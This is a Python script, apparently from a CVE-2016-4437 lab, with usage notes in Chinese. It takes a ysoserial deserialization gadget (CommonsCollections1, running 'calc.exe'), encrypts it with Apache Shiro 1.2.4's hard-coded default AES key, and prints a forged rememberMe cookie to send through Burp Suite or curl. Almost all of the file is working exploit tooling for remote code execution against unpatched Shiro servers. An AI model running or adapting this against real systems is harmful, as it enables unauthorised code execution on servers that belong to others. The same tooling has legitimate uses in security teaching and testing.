#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Shiro-550 (CVE-2016-4437) Payload 加密工具
支持 CommonsCollections1 (CC1) 和 CC3

使用方法:
    1. 先用 YSOSerial 生成 payload:
       java -jar ysoserial.jar CommonsCollections1 "calc.exe" > payload.bin
    
    2. 用这个脚本加密:
       python encrypt_shiro.py payload.bin
    
    3. 复制输出的 rememberMe Cookie 到 Burp Suite

Author: CVE-2016-4437 Lab
"""

import sys
import base64
import os
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

# Shiro 1.2.4 默认硬编码密钥 (Base64)
DEFAULT_KEY = "kPH+bIxk5D2deZiIxcaaaA=="


def encrypt_shiro_payload(payload_bytes, key_base64):
    """
    Shiro AES-128-CBC 加密
    - 使用随机 IV (16字节)
    - PKCS7 填充
    - 返回: Base64(IV + Ciphertext)
    """
    # 解码密钥
    key = base64.b64decode(key_base64)
    
    # 生成随机 IV
    iv = os.urandom(16)
    
    # PKCS7 填充数据
    padded_data = pad(payload_bytes, AES.block_size)
    
    # AES-CBC 加密
    cipher = AES.new(key, AES.MODE_CBC, iv)
    encrypted = cipher.encrypt(padded_data)
    
    # 拼接 IV + 密文，然后 Base64 编码
    result = base64.b64encode(iv + encrypted).decode('utf-8')
    
    return result


def main():
    if len(sys.argv) < 2:
        print("=" * 60)
        print("Shiro-550 Payload 加密工具")
        print("=" * 60)
        print("\n用法:")
        print("  python encrypt_shiro.py <payload_file> [key]")
        print("\n示例:")
        print("  # 加密 CC1 payload")
        print("  python encrypt_shiro.py payload.bin")
        print("")
        print("  # 使用自定义密钥")
        print('  python encrypt_shiro.py payload.bin "kPH+bIxk5D2deZiIxcaaaA=="')
        print("")
        print("=" * 60)
        sys.exit(1)
    
    payload_file = sys.argv[1]
    key = sys.argv[2] if len(sys.argv) > 2 else DEFAULT_KEY
    
    # 检查文件
    if not os.path.exists(payload_file):
        print(f"[-] 错误: 文件不存在: {payload_file}")
        sys.exit(1)
    
    # 读取 payload
    with open(payload_file, 'rb') as f:
        payload = f.read()
    
    print("=" * 60)
    print("Shiro-550 (CVE-2016-4437) Payload 加密工具")
    print("=" * 60)
    print(f"[*] 输入文件: {payload_file}")
    print(f"[*] Payload 大小: {len(payload)} 字节")
    print(f"[*] 使用密钥: {key}")
    
    # 加密
    try:
        encrypted = encrypt_shiro_payload(payload, key)
        print(f"[*] 加密后长度: {len(encrypted)} 字符")
        
        # 输出到屏幕
        print("\n" + "=" * 60)
        print("[+] Cookie 值 (复制到 Burp rememberMe= 后面):")
        print("=" * 60)
        print(f"rememberMe={encrypted}")
        print("=" * 60)
        
        # 同时保存到文件
        output_file = payload_file + ".cookie.txt"
        with open(output_file, 'w') as f:
            f.write(f"rememberMe={encrypted}")
        print(f"\n[+] 已保存到: {output_file}")
        
        # 提供测试命令
        print(f"\n[*] 测试命令:")
        print(f"curl http://localhost:8080/ -H \"Cookie: rememberMe={encrypted[:60]}...\"")
        
    except Exception as e:
        print(f"\n[-] 加密错误: {str(e)}")
        import traceback
        traceback.print_exc()


if __name__ == '__main__':
    main()
